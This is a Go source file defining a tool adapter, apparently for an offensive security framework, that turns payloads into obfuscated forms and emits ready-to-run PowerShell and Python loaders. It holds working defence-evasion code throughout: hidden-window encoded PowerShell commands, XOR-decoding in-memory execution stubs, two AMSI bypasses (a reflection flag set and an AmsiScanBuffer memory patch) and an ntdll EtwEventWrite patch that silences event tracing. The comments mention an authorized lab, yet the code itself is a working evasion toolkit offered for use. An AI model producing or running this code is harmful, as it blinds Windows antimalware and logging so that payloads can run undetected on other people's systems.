package next

import (
	"bytes"
	"compress/gzip"
	"context"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"strings"
	"unicode/utf16"
)

// payloadTransformMaxBytes bounds the in-memory transform so a tool call cannot
// turn into an unbounded allocation. The schema applies the same limit; the
// adapter repeats it for callers that invoke adapters directly.
const payloadTransformMaxBytes = 256 << 10

// payloadTransformAdapter performs deterministic, reversible payload
// transformations and emits real PowerShell memory-patch scripts. These are
// offensive building blocks, not a promise that a particular AV/EDR will miss
// them: efficacy depends on the product, policy and telemetry of the target.
func payloadTransformAdapter(ctx context.Context, args map[string]any) (any, []any, error) {
	technique := strings.TrimSpace(argString(args, "technique"))
	payload := argString(args, "payload")
	key := argString(args, "key")
	if len(payload) > payloadTransformMaxBytes {
		return nil, nil, fmt.Errorf("payload exceeds %d bytes", payloadTransformMaxBytes)
	}
	if ctx.Err() != nil {
		return nil, nil, ctx.Err()
	}
	needsPayload := technique != "amsi_flag" && technique != "amsi_patch" && technique != "etw_patch"
	if needsPayload && payload == "" {
		return nil, nil, fmt.Errorf("technique %q requires non-empty payload", technique)
	}
	out := map[string]any{
		"technique":     technique,
		"source_bytes":  len(payload),
		"bypass_tested": false,
	}
	var encoded string
	switch technique {
	case "base64":
		encoded = base64.StdEncoding.EncodeToString([]byte(payload))
	case "hex":
		encoded = hex.EncodeToString([]byte(payload))
	case "gzip_base64":
		var gzipErr error
		encoded, gzipErr = gzipBase64([]byte(payload))
		if gzipErr != nil {
			return nil, nil, gzipErr
		}
	case "xor_base64":
		keyBytes, keyErr := payloadTransformKey(key)
		if keyErr != nil {
			return nil, nil, keyErr
		}
		encoded = base64.StdEncoding.EncodeToString(xorBytes([]byte(payload), keyBytes))
		out["key_bytes"] = len(keyBytes)
	case "powershell_encoded":
		raw := utf16LE(payload)
		encoded = base64.StdEncoding.EncodeToString(raw)
		out["command"] = "powershell.exe -NoP -NonI -W Hidden -EncodedCommand " + encoded
	case "powershell_xor":
		keyBytes, keyErr := payloadTransformKey(key)
		if keyErr != nil {
			return nil, nil, keyErr
		}
		encoded = base64.StdEncoding.EncodeToString(xorBytes([]byte(payload), keyBytes))
		out["key_bytes"] = len(keyBytes)
		out["script"] = fmt.Sprintf(`$b=[Convert]::FromBase64String('%s')
$k=[Text.Encoding]::UTF8.GetBytes('%s')
for($i=0;$i -lt $b.Length;$i++){$b[$i]=$b[$i] -bxor $k[$i %% $k.Length]}
$s=[Text.Encoding]::UTF8.GetString($b)
[ScriptBlock]::Create($s).Invoke()
`, encoded, escapePowerShellSingleQuoted(key))
	case "python_xor":
		keyBytes, keyErr := payloadTransformKey(key)
		if keyErr != nil {
			return nil, nil, keyErr
		}
		encoded = base64.StdEncoding.EncodeToString(xorBytes([]byte(payload), keyBytes))
		out["key_bytes"] = len(keyBytes)
		out["script"] = fmt.Sprintf(`import base64
_b = base64.b64decode('%s')
_k = base64.b64decode('%s')
exec(compile(bytes(c ^ _k[i %% len(_k)] for i, c in enumerate(_b)), '<authorized-payload>', 'exec'))
`, encoded, base64.StdEncoding.EncodeToString(keyBytes))
	case "amsi_flag":
		out["script"] = withOptionalEncodedPayload(`$t=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
if(-not $t){throw 'AMSI type unavailable'}
$f=$t.GetField('amsiInitFailed','NonPublic,Static')
if(-not $f){throw 'AMSI field unavailable'}
$f.SetValue($null,$true)
`, payload)
	case "amsi_patch":
		out["script"] = withOptionalEncodedPayload(amsiScanBufferPatchScript, payload)
	case "etw_patch":
		out["script"] = withOptionalEncodedPayload(etwEventWritePatchScript, payload)
	default:
		return nil, nil, fmt.Errorf("unsupported technique %q", technique)
	}
	if encoded != "" {
		out["encoded_payload"] = encoded
	}
	if script, ok := out["script"].(string); ok {
		out["script_bytes"] = len(script)
	}
	out["output_bytes"] = len(encoded)
	if script, ok := out["script"].(string); ok {
		out["output_bytes"] = len(script)
	}
	out["verification"] = "static generation only; validate execution and EDR telemetry in your authorized lab"
	return out, nil, nil
}

func payloadTransformKey(key string) ([]byte, error) {
	if len(key) == 0 || len(key) > 128 {
		return nil, fmt.Errorf("key must contain 1..128 printable ASCII bytes")
	}
	for i := 0; i < len(key); i++ {
		if key[i] < 0x20 || key[i] > 0x7e {
			return nil, fmt.Errorf("key must contain only printable ASCII bytes")
		}
	}
	return []byte(key), nil
}

func xorBytes(in, key []byte) []byte {
	out := make([]byte, len(in))
	for i := range in {
		out[i] = in[i] ^ key[i%len(key)]
	}
	return out
}

func gzipBase64(in []byte) (string, error) {
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	if _, err := zw.Write(in); err != nil {
		return "", err
	}
	if err := zw.Close(); err != nil {
		return "", err
	}
	return base64.StdEncoding.EncodeToString(buf.Bytes()), nil
}

func utf16LE(s string) []byte {
	units := utf16.Encode([]rune(s))
	out := make([]byte, len(units)*2)
	for i, u := range units {
		binary.LittleEndian.PutUint16(out[i*2:], u)
	}
	return out
}

func escapePowerShellSingleQuoted(s string) string {
	return strings.ReplaceAll(s, "'", "''")
}

// withOptionalEncodedPayload keeps plaintext out of the generated bootstrap.
// When the patch script runs, the inner script block is decoded only after the
// patch attempt. Whether that attempt succeeds is environment-dependent.
func withOptionalEncodedPayload(prefix, payload string) string {
	if payload == "" {
		return prefix
	}
	encoded := base64.StdEncoding.EncodeToString([]byte(payload))
	return prefix + fmt.Sprintf(`$p=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('%s'))
[ScriptBlock]::Create($p).Invoke()
`, encoded)
}

const amsiScanBufferPatchScript = `$src = @'
using System;
using System.Runtime.InteropServices;
public static class ArtexAmsiPatch {
    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
    private static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
    private static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool VirtualProtect(IntPtr address, UIntPtr size, uint protect, out uint oldProtect);
    public static void Run() {
        IntPtr module = LoadLibrary("amsi.dll");
        if (module == IntPtr.Zero) throw new InvalidOperationException("amsi.dll not loaded");
        IntPtr target = GetProcAddress(module, "AmsiScanBuffer");
        if (target == IntPtr.Zero) throw new InvalidOperationException("AmsiScanBuffer not found");
        byte[] patch = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
        uint oldProtect;
        if (!VirtualProtect(target, (UIntPtr)patch.Length, 0x40, out oldProtect)) throw new InvalidOperationException("VirtualProtect failed");
        Marshal.Copy(patch, 0, target, patch.Length);
        uint ignored;
        VirtualProtect(target, (UIntPtr)patch.Length, oldProtect, out ignored);
    }
}
'@
Add-Type -TypeDefinition $src
[ArtexAmsiPatch]::Run()
`

const etwEventWritePatchScript = `$src = @'
using System;
using System.Runtime.InteropServices;
public static class ArtexEtwPatch {
    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
    private static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
    private static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool VirtualProtect(IntPtr address, UIntPtr size, uint protect, out uint oldProtect);
    public static void Run() {
        IntPtr module = LoadLibrary("ntdll.dll");
        if (module == IntPtr.Zero) throw new InvalidOperationException("ntdll.dll not loaded");
        IntPtr target = GetProcAddress(module, "EtwEventWrite");
        if (target == IntPtr.Zero) throw new InvalidOperationException("EtwEventWrite not found");
        byte[] patch = new byte[] { 0xC3 };
        uint oldProtect;
        if (!VirtualProtect(target, (UIntPtr)patch.Length, 0x40, out oldProtect)) throw new InvalidOperationException("VirtualProtect failed");
        Marshal.Copy(patch, 0, target, patch.Length);
        uint ignored;
        VirtualProtect(target, (UIntPtr)patch.Length, oldProtect, out ignored);
    }
}
'@
Add-Type -TypeDefinition $src
[ArtexEtwPatch]::Run()
`
